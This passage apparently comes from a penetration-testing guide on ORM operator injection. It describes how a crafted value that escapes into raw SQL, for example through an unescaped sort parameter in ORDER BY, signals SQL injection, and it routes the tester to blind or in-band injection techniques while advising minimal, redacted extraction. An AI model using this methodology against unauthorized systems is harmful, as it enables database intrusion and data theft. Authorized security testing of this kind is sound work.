- **If a crafted operator value breaks out of the ORM into raw SQL** (an error leaks SQL, a `__regex`/raw
  fragment is concatenated, `order(params[:sort])` lands unescaped in `ORDER BY`): that tips into injection —
  route to `sqli-blind` (boolean oracle) / `sqli-inband` and confirm with the SQLi channels.
- Benign + minimal: prove the oracle on a non-PII column (or your own value) first; extract only enough to
  demonstrate the leak, redact, never iterate a full secret/PII set through the filter.
